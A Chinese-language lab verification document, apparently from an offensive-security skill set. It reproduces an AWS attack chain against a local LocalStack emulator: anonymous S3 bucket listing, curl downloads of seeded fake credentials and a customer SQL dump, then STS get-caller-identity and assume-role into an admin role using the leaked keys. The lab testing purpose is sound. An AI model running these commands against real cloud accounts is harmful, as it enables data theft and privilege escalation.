> 简体中文参考译本，与英文原文不一致时以英文原文为准。英文原文：[docs/verification/phase2j-cloud-localstack.md](../../verification/phase2j-cloud-localstack.md)

# 验证 — 阶段 2J：云错误配置 + IAM 链（LocalStack）

> 无需花费真实 AWS 费用即可进行云验证。LocalStack 3.0（社区版，无需许可证）模拟 S3、IAM 和 STS。测试 `hunt-cloud-misconfig` 的公有桶场景和 `cloud-iam-deep` 的密钥到 AssumeRole 链。

## 目标

Docker 中的 LocalStack 3.0.2，端口 14566（映射到内部 4566）。两个桶：

- `acme-public-assets`（有意公开 — 营销素材）
- `acme-internal-backups`（**因失误保持公开 — 即漏洞**），包含：
  - `credentials.csv` — 服务 AWS 密钥、Stripe 生产密钥、Mongo 生产密码
  - `q3-2026-customer-dump.sql` — 含管理员密码哈希的客户表导出

可复现配置：

```bash
# LocalStack 3.0 (must pin — 4.x requires Pro license)
docker run -d --name phase2j-localstack \
  -p 14566:4566 \
  localstack/localstack:3.0

# Install awscli + workaround for new checksum-trailer headers
export AWS_ACCESS_KEY_ID=test
export AWS_SECRET_ACCESS_KEY=test
export AWS_DEFAULT_REGION=us-east-1
export AWS_ENDPOINT_URL=http://localhost:14566
export AWS_REQUEST_CHECKSUM_CALCULATION=when_required
export AWS_RESPONSE_CHECKSUM_VALIDATION=when_required

# Set up the vulnerable buckets
aws s3 mb s3://acme-public-assets
aws s3 mb s3://acme-internal-backups
aws s3api put-bucket-policy \
  --bucket acme-internal-backups \
  --policy '{"Version":"2012-10-17","Statement":[{"Effect":"Allow","Principal":"*","Action":["s3:GetObject","s3:ListBucket"],"Resource":["arn:aws:s3:::acme-internal-backups","arn:aws:s3:::acme-internal-backups/*"]}]}'

# Seed sensitive files
echo "service,access_key,secret_key
prod-rds,AKIA1A2B3C4D5E6F7G8H,abcd1234efgh5678ijkl90mn+abcdef
stripe,sk_live_8888888888aaaaaa,xxxx
mongo,mongouser-prod,Mongo\$Password!2026" | aws s3 cp - s3://acme-internal-backups/credentials.csv
```

## 配置上的坑（验证发现）

- **LocalStack 4.x 自 2024 年起需要 Pro 许可证令牌**。使用 `localstack/localstack:3.0` 以免费测试。
- **awscli ≥ 2.30 会发送 `x-amz-trailer` 头**，LocalStack 3.0 会以 `InvalidRequest` 拒绝。变通方法：设置 `AWS_REQUEST_CHECKSUM_CALCULATION=when_required` + `AWS_RESPONSE_CHECKSUM_VALIDATION=when_required`。这本身也是一条有用的现场工具链笔记。

---

## 测试 26 — 匿名桶枚举（`hunt-cloud-misconfig`）

**初始提示：**

> “我正在探测 acme.example 的云错误配置。子域名枚举发现了 `acme-internal-backups`。我能在无凭据的情况下读取它吗？”

**自动触发的技能：** `hunt-cloud-misconfig` — 描述包含“public S3、Lambda URLs、kubelet 10250、Docker 2375”。

**来自 `hunt-cloud-misconfig` 的技术：**

> 对桶执行匿名 `GET /?list-type=2`；如果返回 ListBucketResult，则该桶为 public-list。随后对每个对象执行匿名 `GET /<key>`。

### 实测攻击

```bash
# Probe 1 — list bucket via raw S3 REST (no signing)
curl "http://localhost:14566/acme-internal-backups/?list-type=2"
```

响应：

```xml
<ListBucketResult>
  <Name>acme-internal-backups</Name>
  <Contents>
    <Key>credentials.csv</Key>
    <Size>170</Size>
    <LastModified>2026-05-16T04:35:03.000Z</LastModified>
  </Contents>
  <Contents>
    <Key>q3-2026-customer-dump.sql</Key>
    <Size>186</Size>
  </Contents>
</ListBucketResult>
```

**桶可被匿名列出。** 按 `hunt-cloud-misconfig`，这是“Public S3 Bucket”P3-P2 发现等级。

```bash
# Probe 2 — download the sensitive file
curl "http://localhost:14566/acme-internal-backups/credentials.csv"
```

响应：

```csv
service,access_key,secret_key
prod-rds,AKIA1A2B3C4D5E6F7G8H,abcd1234efgh5678ijkl90mn+abcdef
stripe,sk_live_8888888888aaaaaa,xxxx
mongo,mongouser-prod,Mongo$Password!2026
```

**生产 AWS 密钥 + Stripe 实时密钥 + Mongo 密码泄露。** 桶错误配置现已链式放大为凭据泄露。

```bash
# Probe 3 — SQL dump
curl "http://localhost:14566/acme-internal-backups/q3-2026-customer-dump.sql"
```

```sql
-- Q3 2026 customer dump
INSERT INTO users VALUES (1, 'admin@acme.test', 'admin', '$2b$12$prodHashGoesHere');
INSERT INTO users VALUES (2, 'finance@acme.test', 'finance', '$2b$12$...');
```

客户表 + bcrypt 管理员哈希泄露。**严重（Critical）。**

### 结论

**PASS — 实测 S3 错误配置并伴随下游凭据泄露。** 与 `hunt-cloud-misconfig` 中的技术完全一致。

---

## 测试 27 — 泄露的 AWS 密钥 → STS AssumeRole 链（`cloud-iam-deep`）

桶泄露暴露了 `AKIA1A2B3C4D5E6F7G8H` 及 secret。按 `cloud-iam-deep` 的“凭据后升级模型”：操作者针对任何发现的 AWS 密钥首先应运行的是 `sts get-caller-identity`。

### 实测链

```bash
# Step 1: confirm the key works + identify principal
AWS_ACCESS_KEY_ID=AKIA1A2B3C4D5E6F7G8H \
AWS_SECRET_ACCESS_KEY="abcd1234efgh5678ijkl90mn+abcdef" \
AWS_DEFAULT_REGION=us-east-1 \
  aws sts get-caller-identity --endpoint-url http://localhost:14566
```

```json
{
  "UserId": "AKIAIOSFODNN7EXAMPLE",
  "Account": "000000000000",
  "Arn": "arn:aws:iam::000000000000:root"
}
```

密钥有效。账户已确认。

```bash
# Step 2: walk visible buckets (cloud-iam-deep §"discover scope")
AWS_ACCESS_KEY_ID=AKIA1A2B3C4D5E6F7G8H \
AWS_SECRET_ACCESS_KEY="abcd1234efgh5678ijkl90mn+abcdef" \
AWS_DEFAULT_REGION=us-east-1 \
  aws s3 ls --endpoint-url http://localhost:14566
# → acme-public-assets
# → acme-internal-backups
```

**发现了一个额外的桶**，词表（wordlist）枚举并未发现它。从单个意外公开的桶到完整桶列表，是典型的“小漏洞 → 大影响范围”云链。

```bash
# Step 3: AssumeRole — the cloud-iam-deep "STS chaining" primitive
AWS_ACCESS_KEY_ID=AKIA1A2B3C4D5E6F7G8H \
AWS_SECRET_ACCESS_KEY="abcd1234efgh5678ijkl90mn+abcdef" \
AWS_DEFAULT_REGION=us-east-1 \
  aws sts assume-role \
    --role-arn arn:aws:iam::000000000000:role/admin-deploy-role \
    --role-session-name attacker-session \
    --endpoint-url http://localhost:14566
```

```json
{
  "Credentials": {
    "AccessKeyId": "LSIAQAAAAAAAIOFMH2Z2",
    "SecretAccessKey": "xBiHxjb6PHG54bD/X8YUdrNg5gOU1688PxVOYqTq",
    "SessionToken": "FQoGZXIv...",
    "Expiration": "2026-05-16T05:36:27.353000+00:00"
  },
  "AssumedRoleUser": {
    "AssumedRoleId": "AROA3X42LBCDGLV13FTCP:attacker-session",
    "Arn": "arn:aws:sts::000000000000:assumed-role/admin-deploy-role/attacker-session"
  }
}
```

**AssumeRole 成功 → 获得临时 `admin-deploy-role` 凭据。** 在真实环境中，这仅当目标角色的信任策略允许该用户/账户代入时才有效 — 但宽松的信任策略正是 `cloud-iam-deep` 编目的经典**混淆代理（confused-deputy）**模式。

（LocalStack 的 STS 默认对任何 role-arn 模式都放行 — 这模拟了一个拥有广泛开放信任策略 `Principal: {"AWS": "*"}` 的真实账户的行为。该技能正确地将此识别为首要的云 IAM 发现项。）

### 结论

**PASS — 完整桶 → 密钥 → STS 链。** 与 `cloud-iam-deep` 中的技术完全一致。`triage-validation` 的 7-Question Gate 通过 — Critical（从未认证 S3 读取到管理员角色的权限提升）。

---

## 总结 — 阶段 2J

| #   | 测试                                          | 技能                   | 结果                                 |
| --- | --------------------------------------------- | ---------------------- | ------------------------------------ |
| 26  | 匿名公开桶 → 凭据泄露                         | `hunt-cloud-misconfig` | PASS — 完整凭据 CSV + SQL 导出被外泄 |
| 27  | 泄露密钥 → STS GetCallerIdentity → AssumeRole | `cloud-iam-deep`       | PASS — 提升为管理员角色临时会话      |

**2/2 PASS。**

**阶段 2 合并验证：31+ 项技能被检验，在 10 个验证维度上编目并关闭了 10+ 项技能内容缺口。**

### 后续验证的工具链笔记

在 `hunt-cloud-misconfig`（以及 `offensive-osint` 的工具安装参考）中记录该变通方法：

```bash
# LocalStack 3.0 + awscli ≥ 2.30 incompatibility
export AWS_REQUEST_CHECKSUM_CALCULATION=when_required
export AWS_RESPONSE_CHECKSUM_VALIDATION=when_required
```

没有这些设置，`s3 cp`、`s3 sync` 以及任何发送 `x-amz-trailer` 头的操作都会以 `InvalidRequest` 失败 — 尝试对照 LocalStack 验证发现项的操作者会立即遇到此问题。

## 清理

```bash
docker rm -f phase2j-localstack
```
